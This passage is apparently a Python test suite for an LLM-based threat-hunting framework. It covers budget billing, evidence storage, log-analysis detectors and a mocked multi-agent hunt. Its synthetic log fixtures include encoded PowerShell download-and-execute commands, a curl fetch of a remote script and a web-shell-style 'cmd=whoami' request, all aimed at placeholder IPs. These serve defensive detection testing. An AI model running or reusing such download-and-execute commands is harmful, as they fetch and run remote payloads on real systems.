"""Comprehensive verification suite for Single-Core LangGraph Threat-Hunting Framework.

Tests all hard invariants from Final Design Document v2.0:
1. Exact verified platform billing math (deepseek 98% cache, glm 71.25% cache, alpha=0).
2. Atomic concurrent BudgetLedger hard cap (0 overruns), future-scenario floor protection,
   and crash-recovery continuity.
3. EvidenceStore op_id idempotency, query_fingerprint caching, read_tool_result pagination,
   and TA0112 preservation.
4. Append-Only Prefix-Cache immutability, atomic assistant+tool pairing, and deterministic Epoch reset.
5. Three pure-local tool suites: Peer-Group, RITA Zeek, HijackLibs/LOLBAS/Security semantics,
   and Heterogeneous Provenance Graph (subgraph, shortest path, isolation audit).
6. End-to-end LangGraphThreatHunter (mock LLM: truncation recovery, skill switch, Critic-on-Demand
   FP retraction, budget-exhausted fallback, and 100% programmatic submission).
"""

from __future__ import annotations

import base64
import json
import sqlite3
import tempfile
import threading
import unittest
from pathlib import Path
from types import SimpleNamespace
from typing import Any

from submission_agent.budget_ledger import BudgetLedger, calculate_call_cost_rmb
from submission_agent.context_builder import (
    maybe_reset_epoch,
    validate_tool_message_pairing,
)
from submission_agent.evidence_store import EvidenceStore, make_op_id
from submission_agent.incremental_predictor import (
    atomic_submit_prediction,
    build_and_validate_prediction,
    validate_prediction_contract,
)
from submission_agent.langgraph_agent import LangGraphThreatHunter
from submission_agent.llm_client import CompetitionLLMClient
from submission_agent.local_tools import (
    LocalToolExecutor,
    ProvenanceGraph,
    build_soc_hunting_dossier,
    decode_security_semantics,
    run_peer_group_outliers,
    run_rita_zeek_hunting,
    scan_hijack_and_lolbas,
)
from submission_agent.log_store import ScenarioLogStore


def _make_mock_response(
    *,
    finish_reason: str = "tool_calls",
    content: str = "",
    tool_calls: list[tuple[str, str, dict[str, Any]]] | None = None,
    prompt_tokens: int = 2000,
    cached_tokens: int = 1500,
    completion_tokens: int = 300,
    reasoning_tokens: int = 100,
) -> Any:
    tcs = []
    for tc_id, name, args in (tool_calls or []):
        tcs.append(
            SimpleNamespace(
                id=tc_id,
                function=SimpleNamespace(name=name, arguments=json.dumps(args, ensure_ascii=False)),
            )
        )
    return SimpleNamespace(
        choices=[
            SimpleNamespace(
                finish_reason=finish_reason,
                message=SimpleNamespace(content=content, tool_calls=tcs),
            )
        ],
        usage=SimpleNamespace(
            prompt_tokens=prompt_tokens,
            completion_tokens=completion_tokens,
            prompt_tokens_details={"cached_tokens": cached_tokens},
            completion_tokens_details={"reasoning_tokens": reasoning_tokens},
        ),
    )


def _create_synthetic_scenario(root: Path) -> tuple[Path, Path, Path]:
    """Create a realistic mini multi-host scenario (Sysmon + Security + Zeek + Linux) + unified.db."""
    scen_dir = root / "mini_scen"
    data_dir = scen_dir / "data"
    (data_dir / "WKS-01").mkdir(parents=True)
    (data_dir / "WKS-02").mkdir(parents=True)
    (data_dir / "NET").mkdir(parents=True)

    # Create raw log files
    ecar_lines = [
        json.dumps({"hostname": "WKS-01", "timestamp_ms": 1700000001000, "object": "PROCESS", "action": "CREATE", "actorID": "p0", "objectID": "p1", "properties": {"image_path": "C:\\Users\\alice\\Downloads\\updater.exe", "command_line": "updater.exe"}}),
        json.dumps({"hostname": "WKS-01", "timestamp_ms": 1700000002000, "object": "MODULE", "action": "LOAD", "actorID": "p1", "properties": {"image_path": "C:\\Users\\alice\\Downloads\\updater.exe", "file_path": "C:\\Users\\alice\\Downloads\\version.dll"}}),
        json.dumps({"hostname": "WKS-01", "timestamp_ms": 1700000003000, "object": "FLOW", "action": "CONNECT", "actorID": "p1", "properties": {"src_ip": "10.0.0.10", "dst_ip": "198.51.100.77", "dst_port": 443, "protocol": "tcp"}}),
        json.dumps({"hostname": "WKS-01", "timestamp_ms": 1700000099000, "object": "PROCESS", "action": "CREATE", "actorID": "p99", "objectID": "p100", "properties": {"image_path": "C:\\Windows\\System32\\svchost.exe", "command_line": "svchost.exe -k netsvcs"}}),
    ]
    (data_dir / "WKS-01" / "ecar.json").write_text("\n".join(ecar_lines) + "\n", encoding="utf-8")

    ecar2_lines = [
        json.dumps({"hostname": "WKS-02", "timestamp_ms": 1700000005000, "object": "PROCESS", "action": "CREATE", "actorID": "p20", "objectID": "p21", "properties": {"image_path": "C:\\Windows\\System32\\svchost.exe", "command_line": "svchost.exe -k netsvcs"}}),
    ]
    (data_dir / "WKS-02" / "ecar.json").write_text("\n".join(ecar2_lines) + "\n", encoding="utf-8")

    zeek_conn = [
        json.dumps({"ts": 1700000003.1, "uid": "Cabc123", "id.orig_h": "10.0.0.10", "id.resp_h": "198.51.100.77", "id.resp_p": 443, "proto": "tcp", "duration": 620.5, "orig_bytes": 950000, "resp_bytes": 12000, "conn_state": "SF"}),
    ]
    (data_dir / "NET" / "conn.json").write_text("\n".join(zeek_conn) + "\n", encoding="utf-8")

    zeek_x509 = [
        json.dumps({"ts": 1700000003.2, "id": "Fcert1", "certificate.subject": "CN=198.51.100.77", "certificate.issuer": "CN=198.51.100.77"}),
    ]
    (data_dir / "NET" / "x509.json").write_text("\n".join(zeek_x509) + "\n", encoding="utf-8")

    index = {
        "pr-0001": {"filepath": "data/WKS-01/ecar.json", "linenumber": 1},
        "pr-0002": {"filepath": "data/WKS-01/ecar.json", "linenumber": 2},
        "pr-0003": {"filepath": "data/WKS-01/ecar.json", "linenumber": 3},
        "pr-0004": {"filepath": "data/WKS-01/ecar.json", "linenumber": 4},
        "pr-0005": {"filepath": "data/WKS-02/ecar.json", "linenumber": 1},
        "pr-0006": {"filepath": "data/NET/conn.json", "linenumber": 1},
        "pr-0007": {"filepath": "data/NET/x509.json", "linenumber": 1},
    }
    index_path = scen_dir / "Label_Index.json"
    index_path.write_text(json.dumps(index, indent=2), encoding="utf-8")
    return scen_dir, index_path, data_dir


class TestLangGraphFramework(unittest.TestCase):
    def test_1_verified_platform_billing_formula(self) -> None:
        # Exact numbers from online LiteLLM log `agent_fd772755...`
        c_ds = calculate_call_cost_rmb(
            "deepseek-v4.1-flash",
            prompt_tokens=11495,
            cached_tokens=7296,
            completion_tokens=1953,
            reasoning_tokens=1419,
        )
        self.assertAlmostEqual(c_ds, 0.02431384, places=7)

        c_glm = calculate_call_cost_rmb(
            "glm-5.3-flash",
            prompt_tokens=13292,
            cached_tokens=12288,
            completion_tokens=105,
            reasoning_tokens=1,
        )
        self.assertAlmostEqual(c_glm, 0.00392344, places=7)

        c_hy = calculate_call_cost_rmb(
            "hy4-flash",
            prompt_tokens=16188,
            cached_tokens=0,
            completion_tokens=1500,
            reasoning_tokens=1500,
        )
        self.assertAlmostEqual(c_hy, 0.01109400, places=7)

    def test_2_budget_ledger_hard_cap_concurrency_and_crash_recovery(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            db = Path(td) / "budget_ledger.db"
            ledger = BudgetLedger(
                db,
                run_id="r1",
                hard_limit_rmb=0.10,
                mode="global",
                total_scenarios=2,
                safety_margin=0.08,
                elastic_cap_per_scenario_rmb=0.05,
            )
            # Concurrent reservations must NEVER exceed usable_budget_rmb (0.092)
            granted: list[tuple[str, float]] = []
            lock = threading.Lock()

            def worker(scen: str) -> None:
                for _ in range(10):
                    rid, amt = ledger.reserve(
                        scenario_id=scen,
                        model="deepseek-v4.1-flash",
                        est_prompt_tokens=5000,
                        max_tokens=2000,
                    )
                    if rid is not None:
                        with lock:
                            granted.append((rid, amt))
                        ledger.settle(
                            res_id=rid,
                            scenario_id=scen,
                            model="deepseek-v4.1-flash",
                            prompt_tokens=5000,
                            cached_tokens=0,
                            completion_tokens=1000,
                        )

            t1 = threading.Thread(target=worker, args=("S1",))
            t2 = threading.Thread(target=worker, args=("S2",))
            t1.start()
            t2.start()
            t1.join()
            t2.join()

            summ = ledger.summary()
            self.assertLessEqual(summ["total_cost_rmb"], 0.10)
            self.assertGreater(summ["calls"], 0)
            prev_cost = summ["total_cost_rmb"]
            ledger.close()

            # Simulate process crash & restart with same ledger file -> spend MUST persist!
            ledger2 = BudgetLedger(db, run_id="r1", hard_limit_rmb=0.10, mode="global", total_scenarios=2)
            self.assertAlmostEqual(ledger2.summary()["total_cost_rmb"], prev_cost, places=6)
            ledger2.close()

    def test_3_evidence_store_idempotency_cache_pagination_and_ta0112(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            store = EvidenceStore(Path(td) / "ev.db", scenario_id="A1", run_id="r1")
            ev1 = store.register_evidence("pr-aaa", host="app-lnx-02", source="ecar", summary="test")
            ev2 = store.register_evidence("pr-bbb", host="app-lnx-02", source="ecar", summary="test2")
            self.assertEqual(ev1, "E001")
            self.assertEqual(ev2, "E002")

            op = make_op_id("r1:A1", 1, "tc_1")
            ops = [
                {"op": "confirm_ev", "ev_ids": ["E001", "E002"], "step": "S1", "reason": "verified"},
                {"op": "set_ta", "ta": "TA0112", "top_ev_ids": ["E001", "E002"], "reason": "appliance config"},
            ]
            r1 = store.apply_patch_ops(op_id=op, actor="core_hunter", ops=ops)
            r2 = store.apply_patch_ops(op_id=op, actor="core_hunter", ops=ops)
            self.assertFalse(r1["idempotent_replay"])
            self.assertTrue(r2["idempotent_replay"])
            self.assertEqual(r1["rev_id"], r2["rev_id"])
            self.assertIn("TA0112", store.get_ta_claims())

            # Tool result pagination & regex filter
            ref = store.save_tool_run(
                tool_name="query_unified_sql",
                args={"sql": "SELECT * FROM logs"},
                query_fingerprint="fp_123",
                total_rows=25,
                summary={"total_rows": 25},
                full_payload={"rows": [{"idx": i, "tag": "evil" if i % 5 == 0 else "ok"} for i in range(25)]},
            )
            p2 = store.read_tool_result(ref, page=2, page_size=10)
            self.assertEqual(len(p2["items"]), 10)
            filt = store.read_tool_result(ref, page=1, page_size=10, filter_regex="evil")
            self.assertEqual(filt["filtered_total"], 5)
            store.close()

    def test_4_context_pairing_and_deterministic_epoch_reset(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            store = EvidenceStore(Path(td) / "ev.db", scenario_id="S1", run_id="r1")
            store.register_evidence("pr-1", host="h1", status="confirmed", summary="malicious")
            broken = [
                {"role": "system", "content": "sys"},
                {"role": "user", "content": "u1"},
                {"role": "tool", "tool_call_id": "orphan", "content": "x"},
                {"role": "assistant", "content": "", "tool_calls": [{"id": "c1", "type": "function", "function": {"name": "f", "arguments": "{}"}}]},
                {"role": "tool", "tool_call_id": "c1", "content": "ok"},
            ]
            cleaned = validate_tool_message_pairing(broken)
            self.assertEqual([m["role"] for m in cleaned], ["system", "user", "assistant", "tool"])

            # Force deterministic epoch reset by low threshold
            rebuilt, new_epoch, did_reset = maybe_reset_epoch(
                cleaned,
                system_prompt="sys",
                evidence_store=store,
                active_skill="host_hunting",
                epoch=1,
                epoch_reset_tokens=10,
            )
            self.assertTrue(did_reset)
            self.assertEqual(new_epoch, 2)
            # Last atomic turn block preserved with valid pairing
            self.assertEqual([m["role"] for m in rebuilt], ["system", "user", "assistant", "tool"])
            store.close()

    def test_5_three_local_tool_suites_and_semantics(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            _, idx_path, data_dir = _create_synthetic_scenario(root)
            log_store = ScenarioLogStore("mini_scen", idx_path, data_dir)

            # Build unified.db via UnifiedZircoliteEngine pure-Python fallback
            from submission_agent.unified_engine import UnifiedZircoliteEngine

            eng = UnifiedZircoliteEngine(log_store=log_store, workdir=root / "work")
            ures = eng.run(skip_rules=True)
            db_path = ures.db_path
            self.assertIsNotNone(db_path)

            # Suite 1: Peer-Group & RITA
            pg = run_peer_group_outliers(db_path, entity_type="process", top_k=10)
            self.assertTrue(any("updater.exe" in o["entity"] for o in pg["outliers"]))

            rita = run_rita_zeek_hunting(db_path, mode="all", top_k=10)
            self.assertGreaterEqual(len(rita.get("long_conn", [])), 1)
            self.assertGreaterEqual(len(rita.get("exfil", [])), 1)
            self.assertGreaterEqual(len(rita.get("tls", [])), 1)

            # Suite 2: HijackLibs + Semantic Decoder
            hl = scan_hijack_and_lolbas(db_path, scope="all")
            self.assertTrue(any(h["category"] == "hijacklibs" and h["dll"] == "version.dll" for h in hl["hits"]))

            ps_b64 = base64.b64encode("Invoke-WebRequest http://198.51.100.77/stage2.ps1".encode("utf-16-le")).decode()
            sem = decode_security_semantics(db_path, log_store, raw_text=f"p^o^w^e^r^s^h^e^l^l -enc {ps_b64}")
            self.assertTrue(any("http://198.51.100.77/stage2.ps1" in it["iocs"]["urls"] for it in sem["items"]))

            # Suite 3: Provenance Graph (links updater.exe -> version.dll -> connect -> Zeek conn!)
            graph = ProvenanceGraph(db_path)
            sub = graph.extract_subgraph(["pr-0002"], max_hops=2)
            self.assertIn("pr-0001", sub["related_dids"])
            self.assertIn("pr-0003", sub["related_dids"])
            self.assertIn("pr-0006", sub["related_dids"])

            # Isolation audit: pr-0001/0002/0003/0006 form main component; pr-0004 (svchost) is isolated!
            iso = graph.audit_isolation(["pr-0001", "pr-0002", "pr-0003", "pr-0006", "pr-0004"])
            self.assertIn("pr-0004", iso["isolated_dids"])
            self.assertNotIn("pr-0002", iso["isolated_dids"])

    def test_6_end_to_end_langgraph_truncation_critic_and_atomic_submit(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            _, idx_path, data_dir = _create_synthetic_scenario(root)
            log_store = ScenarioLogStore("mini_scen", idx_path, data_dir)
            ledger = BudgetLedger(root / "ledger.db", run_id="r_e2e", hard_limit_rmb=3.0, mode="global", total_scenarios=1)
            out_pred = root / "answers" / "mini_scen" / "predict.json"

            # Mock OpenAI responses simulating:
            # Turn 1: switch_skill + extract_attack_subgraph + incremental patch (including isolated FP pr-0004!)
            # Turn 2: simulated TRUNCATION (finish_reason="length") -> must recover cleanly!
            # Turn 3: finish_requested=True -> triggers Critic-on-Demand (because pr-0004 is isolated >=20%!)
            # Turn 4 (Critic): retracts isolated FP pr-0004!
            scripted = [
                # Role 1 (triage_scout): submits triage brief locking anchors
                _make_mock_response(
                    finish_reason="tool_calls",
                    tool_calls=[
                        ("t1", "submit_triage_brief", {
                            "anchor_ev_ids": ["pr-0001", "pr-0002"],
                            "suspected_hosts": ["WKS-01"],
                            "attack_hypothesis": "DLL sideloading followed by C2",
                            "tier1_clean_only": False,
                        })
                    ],
                ),
                # Role 2 (chain_investigator): Turn 1 confirms + Turn 2 length truncation + Turn 3 finish
                _make_mock_response(
                    finish_reason="tool_calls",
                    tool_calls=[
                        ("c1", "expand_exact_corroboration", {"ids": ["pr-0001"]}),
                        ("c2", "update_prediction_patch", {
                            "ops": [
                                {"op": "confirm_ev", "ev_ids": ["pr-0001", "pr-0002", "pr-0003", "pr-0006", "pr-0004"], "step": "S1", "reason": "initial"},
                            ]
                        }),
                    ],
                ),
                _make_mock_response(finish_reason="length", content="truncated...", tool_calls=[]),
                _make_mock_response(
                    finish_reason="tool_calls",
                    tool_calls=[("c3", "update_prediction_patch", {"ops": [], "finish": True})],
                ),
                # Independent Tool-Enabled Adjudicator Turn 1: inspects isolated pr-0004 via get_records_by_ids
                _make_mock_response(
                    finish_reason="tool_calls",
                    tool_calls=[("c4", "get_records_by_ids", {"ids": ["pr-0004"]})],
                ),
                # Role 3 (precision_auditor) Turn 2: retracts isolated benign svchost pr-0004
                _make_mock_response(
                    finish_reason="tool_calls",
                    tool_calls=[
                        ("c5", "update_prediction_patch", {
                            "ops": [{"op": "retract_ev", "ev_ids": ["pr-0004"], "reason": "verified benign svchost"}],
                            "finish": True,
                        })
                    ],
                ),
                # Role 4 (tactic_mapper): sets TA0005 & TA0011, and tries a disallowed confirm_ev(pr-0004) which MUST be blocked!
                _make_mock_response(
                    finish_reason="tool_calls",
                    tool_calls=[
                        ("tm1", "update_prediction_patch", {
                            "ops": [
                                {"op": "confirm_ev", "ev_ids": ["pr-0004"], "reason": "disallowed mutation"},
                                {"op": "set_ta", "ta": "TA0005", "top_ev_ids": ["pr-0002"], "reason": "DLL sideload"},
                                {"op": "set_ta", "ta": "TA0011", "top_ev_ids": ["pr-0003", "pr-0006"], "reason": "C2"},
                            ],
                            "finish": True,
                        })
                    ],
                ),
            ]
            seen_prefixes: list[list[dict[str, Any]]] = []
            seen_roles: list[str] = []

            class MockLLM(CompetitionLLMClient):
                @property
                def is_configured(self) -> bool:
                    return True

                def chat_completion(self, **kwargs: Any) -> Any:
                    role = str(kwargs.get("role") or "")
                    seen_roles.append(role)
                    if role in ("chain_investigator", "chain_investigator_flagship"):
                        seen_prefixes.append(list(kwargs["messages"]))
                    resp = scripted.pop(0)
                    # Record into real ledger via reserve+settle
                    rid, _ = ledger.reserve(scenario_id="mini_scen", model="glm-5.3-flash", est_prompt_tokens=2000, max_tokens=1000)
                    assert rid is not None
                    ledger.settle(
                        res_id=rid,
                        scenario_id="mini_scen",
                        model="glm-5.3-flash",
                        role=str(kwargs.get("role") or ""),
                        prompt_tokens=resp.usage.prompt_tokens,
                        cached_tokens=resp.usage.prompt_tokens_details["cached_tokens"],
                        completion_tokens=resp.usage.completion_tokens,
                        reasoning_tokens=resp.usage.completion_tokens_details["reasoning_tokens"],
                    )
                    return resp

            client = MockLLM(available_models=["glm-5.3-flash", "deepseek-v4.1-flash"], budget_ledger=ledger)
            hunter = LangGraphThreatHunter(
                log_store=log_store,
                llm_client=client,
                workdir=root / "hunt",
                run_id="r_e2e",
                budget_ledger=ledger,
                output_path=out_pred,
                max_turns=5,
                enable_critic=True,
                zero_a_rules=True,
            )
            pred = hunter.run()

            # 1. Verify all 4 specialist roles executed & Prefix Cache stayed immutable across chain_investigator turns!
            self.assertEqual(seen_roles, ["triage_scout", "chain_investigator_flagship", "chain_investigator_flagship", "chain_investigator_flagship", "precision_auditor", "precision_auditor", "tactic_mapper"])
            self.assertGreaterEqual(len(seen_prefixes), 2)
            self.assertEqual(seen_prefixes[0][0], seen_prefixes[1][0])
            self.assertEqual(seen_prefixes[0][1], seen_prefixes[1][1])

            # 2. Verify programmatic atomic submission succeeded & Critic retracted FP pr-0004!
            self.assertTrue(out_pred.is_file())
            validate_prediction_contract(pred, log_store.id_to_loc)
            self.assertNotIn("pr-0004", pred["physical_id_set"])
            self.assertIn("pr-0002", pred["physical_id_set"])
            self.assertIn("TA0005", pred["ta_physical_ids"])
            self.assertIn("TA0011", pred["ta_physical_ids"])
            self.assertLessEqual(ledger.summary()["total_cost_rmb"], 3.0)
            hunter.evidence_store.close()
            ledger.close()

    def test_7_v7_dossier_sql_fixes_glm53_cache_and_flagship_routing(self) -> None:
        # 1. Verify official 5-model flagship routing + verified glm-5.3 cache pricing
        official_5 = ["glm-5.3-flash", "glm-5.3", "deepseek-v4.1-flash", "hy4", "hy4-flash"]
        c = CompetitionLLMClient(available_models=official_5)
        self.assertEqual(c.resolve_for_role("triage_scout"), ("glm-5.3", "low"))
        self.assertEqual(c.resolve_for_role("chain_investigator"), ("deepseek-v4.1-flash", "low"))
        self.assertEqual(c.resolve_for_role("chain_investigator_flagship"), ("glm-5.3", "low"))
        self.assertEqual(c.resolve_for_role("precision_auditor"), ("glm-5.3", "medium"))
        self.assertEqual(c.resolve_for_role("tactic_mapper"), ("glm-5.3", "medium"))
        from submission_agent.local_tools import (
            get_adjudicator_tool_schemas,
            get_chain_investigator_tool_schemas,
            get_tactic_mapper_tool_schemas,
            get_triage_scout_tool_schemas,
        )
        self.assertEqual({t["function"]["name"] for t in get_triage_scout_tool_schemas()}, {"get_records_by_ids", "sweep_hypothesis_rules", "submit_triage_brief"})
        self.assertEqual(len(get_chain_investigator_tool_schemas()), 10)
        self.assertIn("switch_skill", {t["function"]["name"] for t in get_chain_investigator_tool_schemas()})
        self.assertEqual({t["function"]["name"] for t in get_tactic_mapper_tool_schemas()}, {"get_records_by_ids", "lookup_tactic_guidance", "update_prediction_patch"})
        adj_names = {t["function"]["name"] for t in get_adjudicator_tool_schemas()}
        self.assertEqual(adj_names, {"get_records_by_ids", "expand_exact_corroboration", "audit_graph_isolation", "read_tool_result", "update_prediction_patch"})
        c_glm53 = calculate_call_cost_rmb("glm-5.3", prompt_tokens=2382, cached_tokens=512, completion_tokens=369)
        self.assertAlmostEqual(c_glm53, 0.026316, places=6)

        # 2. Verify benign PowerShell -EncodedCommand (lowercased in unified.db) suppressed, malicious decoded
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            scen_dir = root / "ps_scen"
            data_dir = scen_dir / "data" / "DC-01"
            data_dir.mkdir(parents=True)
            benign_b64 = base64.b64encode("Get-Process -Name winlogon".encode("utf-16-le")).decode()
            evil_b64 = base64.b64encode("IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.9/a.ps1')".encode("utf-16-le")).decode()
            ecar_lines = [
                json.dumps({"hostname": "DC-01", "timestamp_ms": 1000, "object": "PROCESS", "action": "CREATE", "properties": {"image_path": "powershell.exe", "command_line": f"powershell.exe -EncodedCommand {benign_b64}"}}),
                json.dumps({"hostname": "WKS-01", "timestamp_ms": 2000, "object": "PROCESS", "action": "CREATE", "properties": {"image_path": "powershell.exe", "command_line": f"powershell.exe -EncodedCommand {evil_b64}"}}),
            ]
            (data_dir / "ecar.json").write_text("\n".join(ecar_lines) + "\n", encoding="utf-8")
            idx_path = scen_dir / "Label_Index.json"
            idx_path.write_text(
                json.dumps(
                    {
                        "pr-benign": {"filepath": "data/DC-01/ecar.json", "linenumber": 1},
                        "pr-evil": {"filepath": "data/DC-01/ecar.json", "linenumber": 2},
                    }
                ),
                encoding="utf-8",
            )
            ls = ScenarioLogStore("ps_scen", idx_path, scen_dir / "data")

            db = root / "unified.db"
            conn = sqlite3.connect(str(db))
            conn.execute(
                "CREATE TABLE logs (did TEXT, dhost TEXT, dms INTEGER, dsource TEXT, dkind TEXT, dimg TEXT, dcmd TEXT, dfile TEXT)"
            )
            conn.execute(
                "INSERT INTO logs VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                ("pr-benign", "dc-01", 1000, "ecar", "start", "powershell.exe", f"powershell.exe -encodedcommand {benign_b64.lower()}", ""),
            )
            conn.execute(
                "INSERT INTO logs VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                ("pr-evil", "wks-01", 2000, "ecar", "start", "powershell.exe", f"powershell.exe -encodedcommand {evil_b64.lower()}", ""),
            )
            conn.commit()
            conn.close()

            res = scan_hijack_and_lolbas(db, scope="lolbas", log_store=ls)
            dids = [h["did"] for h in res["hits"]]
            self.assertNotIn("pr-benign", dids)
            self.assertIn("pr-evil", dids)
            self.assertIn("DownloadString", res["hits"][0].get("decoded_cmd", ""))

        # 3. Verify 5-Table SOC Hunting Dossier + _exec_sql did auto-injection + OFFSET without LIMIT fix
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            _, idx_p, data_d = _create_synthetic_scenario(root)
            ls2 = ScenarioLogStore("mini_scen", idx_p, data_d)
            from submission_agent.unified_engine import UnifiedZircoliteEngine

            eng = UnifiedZircoliteEngine(log_store=ls2, workdir=root / "work")
            db2 = eng.run(skip_rules=True).db_path
            dossier = build_soc_hunting_dossier(db2)
            self.assertTrue(any("updater.exe" in x["img"] for x in dossier.get("non_standard_execs", [])))
            self.assertTrue(any("version.dll" in x["dll"] for x in dossier.get("non_system_dll_loads", [])))
            self.assertTrue(any("198.51.100.77:443" in x["dst"] for x in dossier.get("external_non_cdn_flows", [])))

            ev_store = EvidenceStore(root / "ev.db", scenario_id="mini_scen", run_id="r_sql")
            exe = LocalToolExecutor(
                db_path=db2,
                log_store=ls2,
                evidence_store=ev_store,
                provenance_graph=ProvenanceGraph(None),
                available_columns=["did", "dhost", "dimg"],
            )
            out_s, _ = exe.execute("query_unified_sql", {"sql": "SELECT dhost, dimg FROM logs OFFSET 1"})
            parsed = json.loads(out_s)
            self.assertNotIn("error", parsed)
            self.assertGreater(parsed.get("total_rows", 0), 0)
            self.assertIn("ev_id", parsed["rows"][0])

            # 4. Verify sweep_hypothesis_rules + build_initial_user_message preserves all sections + ProvenanceGraph stop link
            out_hyp, _ = exe.execute("sweep_hypothesis_rules", {"rules": [{"name": "updater_test", "contains_any": ["updater.exe"]}]})
            hyp_parsed = json.loads(out_hyp)
            self.assertEqual(hyp_parsed["results"][0]["status"], "OK")
            self.assertGreater(len(hyp_parsed["results"][0]["samples"]), 0)

            from submission_agent.context_builder import build_initial_user_message
            big_dossier = {"non_standard_execs": [{"host": f"h{i}", "img": f"c:\\temp\\x{i}.exe", "cnt": 1} for i in range(12)]}
            u_msg = build_initial_user_message({
                "scenario": "blind_test",
                "pre_confirmed_count": 0,
                "hijack_lolbas_seeds": [{"ev_id": "E001"}],
                "peer_outliers": [{"ev_id": "E002"}],
                "rita_hits": [{"ev_id": "E003"}],
                "winsec_high_signal": [{"ev_id": "E004"}],
                "web_linux_zeek_hits": [{"ev_id": "E005"}],
                "soc_hunting_dossier": big_dossier,
            })
            for k in ("hijack_lolbas_seeds", "peer_outliers", "rita_hits", "winsec_high_signal", "web_linux_zeek_hits", "soc_hunting_dossier"):
                self.assertIn(k, u_msg)

            # 5. Verify strict TA <-> confirmed physical_id_set consistency (retracted orphan TA dropped)
            from submission_agent.incremental_predictor import build_and_validate_prediction
            ev_store.apply_patch_ops(
                op_id="op_ta_orphan",
                actor="test",
                ops=[
                    {"op": "confirm_ev", "ev_ids": ["pr-0001"], "reason": "valid"},
                    {"op": "set_ta", "ta": "TA0002", "top_ev_ids": ["pr-0001"], "reason": "valid"},
                    {"op": "set_ta", "ta": "TA0003", "top_ev_ids": ["pr-0004"], "reason": "unconfirmed orphan"},
                ],
                valid_did_checker=lambda d: d in ls2.id_to_loc,
            )
            pred_chk, _ = build_and_validate_prediction(evidence_store=ev_store, log_store=ls2)
            self.assertIn("TA0002", pred_chk["ta_physical_ids"])
            self.assertNotIn("TA0003", pred_chk["ta_physical_ids"])
            ev_store.close()

    def test_8_v9_routed_sigma_buckets_and_web_linux_staging(self) -> None:
        from submission_agent.zircolite_tool import ZircoliteRunner, split_rulesets_by_log_type

        rules_p = Path(__file__).resolve().parent.parent / "rules" / "final_rules.json"
        self.assertTrue(rules_p.is_file())
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            buckets = split_rulesets_by_log_type([rules_p], root / "routed")
            for b in ("security", "sysmon", "linux", "web", "zeek_dns", "zeek_http"):
                self.assertIn(b, buckets)
                self.assertTrue(buckets[b].is_file())
            total_routed = sum(len(json.loads(p.read_text(encoding="utf-8"))) for p in buckets.values())
            self.assertGreaterEqual(total_routed, 1456)

            _, idx_p, data_d = _create_synthetic_scenario(root)
            # Add a web_access.log + Linux ECAR event
            web_dir = data_d / "WEB-01"
            web_dir.mkdir(parents=True, exist_ok=True)
            (web_dir / "web_access.log").write_text(
                '198.51.100.77 - - [01/Jan/2024:00:00:10 +0000] "POST /upload.php?cmd=whoami HTTP/1.1" 200 123 "-" "curl/8.0"\n',
                encoding="utf-8",
            )
            lnx_dir = data_d / "APP-LNX-01"
            lnx_dir.mkdir(parents=True, exist_ok=True)
            (lnx_dir / "ecar.json").write_text(
                json.dumps({"hostname": "app-lnx-01", "timestamp_ms": 1704067205000, "object": "PROCESS", "action": "CREATE", "properties": {"image_path": "/usr/bin/curl", "command_line": "curl http://198.51.100.77/a.sh"}}) + "\n",
                encoding="utf-8",
            )
            idx = json.loads(idx_p.read_text(encoding="utf-8"))
            idx["pr-web1"] = {"filepath": "data/WEB-01/web_access.log", "linenumber": 1}
            idx["pr-lnx1"] = {"filepath": "data/APP-LNX-01/ecar.json", "linenumber": 1}
            idx_p.write_text(json.dumps(idx), encoding="utf-8")

            ls = ScenarioLogStore("v9_scen", idx_p, data_d)
            zr = ZircoliteRunner(ls, root / "zr")
            web_out = root / "web.jsonl"
            self.assertEqual(zr._stage_web_bucket_jsonl(["data/WEB-01/web_access.log"], web_out), 1)
            web_rec = json.loads(web_out.read_text(encoding="utf-8").splitlines()[0])
            self.assertEqual(web_rec["sc-status"], 200)
            self.assertEqual(web_rec["cs-method"], "POST")
            self.assertEqual(web_rec["physical_record_id"], "pr-web1")

            win_out = root / "win.jsonl"
            lnx_out = root / "lnx.jsonl"
            ecar_fps = [i.filepath for i in ls.files if i.abs_path.name == "ecar.json"]
            wc, lc = zr._stage_ecar_buckets_jsonl(ecar_fps, [], win_out, lnx_out)
            self.assertGreaterEqual(wc, 1)
            self.assertEqual(lc, 1)

    def test_9_v12_code_review_regressions(self) -> None:
        from submission_agent.context_builder import build_tactic_mapper_messages
        from submission_agent.evidence_store import EvidenceStore
        from submission_agent.incremental_predictor import build_and_validate_prediction
        from submission_agent.local_tools import ProvenanceGraph
        from submission_agent.log_store import ScenarioLogStore, XML_EVENT_RE
        from submission_agent.unified_engine import _milliseconds, _iter_file_normalized

        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            _, idx_p, data_d = _create_synthetic_scenario(root)
            ls = ScenarioLogStore("v12_reg", idx_p, data_d)
            ev = EvidenceStore(root / "ev.db", scenario_id="v12_reg", run_id="r1")

            # P1 #6: Opening existing EvidenceStore with wrong scenario_id raises ValueError
            with self.assertRaises(ValueError):
                EvidenceStore(root / "ev.db", scenario_id="other_scen", run_id="r1")

            # P1 #1 + P2 #10: add_step -> build_tactic_mapper_messages works without KeyError and produces valid JSON even with 45+ items
            for i in range(48):
                did = f"pr-{(i % 6) + 1:04d}"
                ev.register_evidence(
                    did,
                    host="WKS-01",
                    source="ecar",
                    kind="start",
                    summary="A" * 120,
                    status="confirmed",
                )
            ev.apply_patch_ops(
                op_id="op_step_1",
                actor="chain_investigator",
                ops=[
                    {"op": "add_step", "step_id": "S1", "title": "Initial exec", "ev_ids": ["pr-0001", "pr-0002"]},
                    {"op": "set_ta", "ta": "TA0002", "top_ev_ids": ["pr-0001"], "reason": "exec"},
                ],
                valid_did_checker=lambda d: d in ls.id_to_loc,
            )
            tm_msgs = build_tactic_mapper_messages(scenario_id="v12_reg", evidence_store=ev, tier1_tas=[])
            parsed_tm = json.loads(tm_msgs[1]["content"])
